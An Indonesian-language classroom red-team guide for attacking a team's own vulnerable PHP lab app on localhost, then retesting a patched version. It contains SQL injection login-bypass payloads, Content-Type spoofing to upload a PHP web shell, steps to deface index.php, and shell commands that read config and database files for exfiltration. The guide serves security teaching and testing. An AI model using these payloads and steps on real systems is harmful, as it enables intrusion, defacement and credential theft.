# 🔴 PANDUAN LENGKAP RED TEAM 2 — Manual & Tools

> **Tema:** Unrestricted File Upload → Web Shell → Defacing → Data Breach
> **Target:** `blue-team/v1-vulnerable` (PHP rentan)
> **Tujuan:** Buktikan celah keamanan bisa dieksploitasi, lalu tunjukkan v2 memblokir semuanya.

---

## 👥 Peran & Alur Serangan

| # | Nama | Peran | Aksi |
|---|------|-------|------|
| 1 | **Adit** | Recon | Petakan target pakai Burp Suite (intercept & site map) |
| 2 | **Kelvin** | SQLi Bypass | Injeksi SQL → session admin |
| 3 | **Arsa** | Upload Webshell | Deploy `shell.php` dengan Content-Type spoofing |
| 4 | **Ali** | Deface | Upload deface → overwrite `index.php` |
| 5 | **Lutfi** | Data Exfil | Curi `portal.db` → bongkar kredensial |
| 6 | **Andi** | Re-Test v2 | Buktikan semua serangan gagal di v2 |

---

## 🛠️ Persiapan (Semua)

### Tools yang dibutuhkan
- **Browser** (Chrome/Firefox)
- **Burp Suite Community** — buat Adit & Kelvin
- **Python 3** — buat tools Arsa
- **Terminal**

### Jalankan target v1
```bash
cd blue-team
./run_v1.sh          # http://127.0.0.1:8000
```

---

# 📖 BAGIAN MANUAL (Tanpa Tools Otomatis)

Cara ini **full manual** — pakai browser + Burp Suite. Cocok buat dipelajari & direkam video.

---

## 🔍 FASE 1 — RECON (Adit)

### 1.1 Setup Burp Suite Proxy
1. Buka **Burp Suite** → tab **Proxy** → **Intercept** → pastikan `Intercept is on`
2. Set proxy browser ke `127.0.0.1:8080`
3. Browser buka target → semua request lewat Burp

### 1.2 Mapping Endpoint
1. Buka `http://127.0.0.1:8000/` → halaman utama
2. Buka `http://127.0.0.1:8000/login.php` → halaman login
3. Login normal dulu buat lihat dashboard:
   - Username: `admin`
   - Password: `AdminKampus#2026`
4. Buka `http://127.0.0.1:8000/dashboard.php` → ada form "Unggah Media"

### 1.3 Temuan Recon
Buka **Burp → Target → Site map**, lo bakal lihat:
```
/
├── index.php          (halaman utama)
├── login.php          (login — target SQLi)
├── dashboard.php      (panel admin)
├── upload.php         (upload — target file upload)
├── api_posts.php      (JSON API)
├── logout.php
└── uploads/           (folder upload — bisa diakses!)
```

**Inspeksi form upload** (DevTools → Elements):
```html
<input type="file" accept=".jpg,.jpeg,.png" />
```
> `accept` cuma validasi **di browser** — bisa di-bypass dengan Burp!

**Kesimpulan Adit:**
- ✅ Endpoint upload: `POST /upload.php`
- ✅ Validasi cuma `Content-Type` header (client-side spoofable)
- ✅ File disimpan di `uploads/` dengan **nama asli** (PHP bisa dieksekusi)

---

## 💉 FASE 2 — SQLi BYPASS (Kelvin)

### 2.1 Intercept request login
1. Burp → **Intercept ON**
2. Buka `login.php`, isi bebas (contoh: `test` / `test`)
3. Klik Masuk → Burp nangkep:

```http
POST /login.php HTTP/1.1
Host: 127.0.0.1:8000
Content-Type: application/x-www-form-urlencoded

username=test&password=test
```

### 2.2 Modify payload
Ubah body jadi:
```http
username=admin' --&password=x
```
> `admin'` nutup string SQL, `--` bikin sisa query jadi komentar

### 2.3 Forward
1. Klik **Forward**
2. Response: `302 Found` + `Location: dashboard.php`
3. **🎉 MASUK sebagai admin tanpa password!**

---

## 🐚 FASE 3 — UPLOAD WEBSHELL (Arsa)

### 3.1 Intercept upload
1. Burp **Intercept ON**
2. Di dashboard → form "Unggah Media" → pilih `shell.php`
3. Klik Upload → Burp nangkep:

```http
POST /upload.php HTTP/1.1
Content-Type: multipart/form-data; boundary=----WebKitFormBoundary
Cookie: PHPSESSID=...

------WebKitFormBoundary
Content-Disposition: form-data; name="file"; filename="shell.php"
Content-Type: application/x-php      ← INI DICEK SERVER!

<?php ...kode shell...
------WebKitFormBoundary--
```

### 3.2 Spoof Content-Type
Ubah baris:
```
Content-Type: application/x-php
```
menjadi:
```
Content-Type: image/jpeg
```

### 3.3 Forward & verifikasi
1. Klik **Forward**
2. Response: `{"status":"ok","saved_as":"shell.php"}`
3. Buka `http://127.0.0.1:8000/uploads/shell.php`
4. **🎉 Web shell muncul!**

---

## 🔥 FASE 4 — DEFACE (Ali)

### 4.1 Buka shell lo
```
http://127.0.0.1:8000/uploads/shell.php
```

### 4.2 Upload & Overwrite (panel merah paling atas)
1. Di section **"💀 DEFACE: UPLOAD & OVERWRITE"**
2. Klik "Pilih file" → cari `deface_page.html`
3. Target otomatis: `../index.php` (jangan diubah!)
4. Klik **"⚠️ OVERWRITE SEKARANG"**
5. Muncul status hijau: **"OVERWRITE BERHASIL!"**

### 4.3 Verifikasi
Buka `http://127.0.0.1:8000/` → 💀 **HACKED BY RED TEAM 2!**

---

## 🗄️ FASE 5 — DATA EXFIL (Lutfi)

### 5.1 Via command line shell
Di shell lo, command line (kanan atas), jalankan:
```bash
base64 ../portal.db
```
Copy output base64 → decode → simpan `stolen_portal.db`

### 5.2 Bongkar database
```bash
sqlite3 stolen_portal.db "SELECT * FROM users"
```
→ **KREDENSIAL ADMIN TERBONGKAR!**

---

## 🛡️ FASE 6 — RE-TEST v2 (Andi)

1. Alya switch: `./run_v2.sh`
2. Ulangi semua serangan → **semua GAGAL!**
3. Buka `http://127.0.0.1:8000/soc.php` → semua serangan tercatat!

---

# ⚡ BAGIAN TOOLS OTOMATIS (Arsa's Arsenal)

Cara cepat pakai script Python buatan Arsa.

```bash
cd red-team

# 1. Kelvin — SQLi bypass (dapetin cookie)
python3 sqli_login.py http://127.0.0.1:8000
#   → output: cookie.txt

# 2. Arsa — upload shell (default shell.php)
python3 upload_webshell.py http://127.0.0.1:8000
#   → output: webshell_url.txt

# 3. Ali — buka browser, akses URL di webshell_url.txt
#   → upload deface → overwrite index.php

# 4. Lutfi — curi database
python3 db_exfil.py http://127.0.0.1:8000

# 5. Andi — re-test v2 (upload PNG valid harus BERHASIL)
python3 test_normal_upload.py http://127.0.0.1:8000
```

---

## 📝 Referensi Cepat

### SQLi Payload
```
username=admin' --
username=admin' OR '1'='1
username=dosen' UNION SELECT 1,2,3,4--
```

### Content-Type Spoofing
```
Asli:       Content-Type: application/x-php
Spoof:      Content-Type: image/jpeg
```

### Command di shell.php
```bash
whoami                    # user server
id                        # info user
ls -la ../                # lihat folder root
cat ../config.php         # baca config
cat ../portal.db          # baca database (binary, pake base64)
base64 ../portal.db       # extract database
```

### Endpoint target v1
```
GET  /                  → homepage
POST /login.php         → login (SQLi)
GET  /dashboard.php     → panel (perlu login)
POST /upload.php        → upload (file upload vuln)
GET  /api_posts.php     → JSON API
GET  /uploads/<file>    → file terupload (shell!)
```

---

## ⚠️ ETIKA

- HANYA untuk localhost milik Tim 2
- JANGAN ke website orang lain tanpa izin tertulis
- Ini simulasi akademik — bukan serangan sungguhan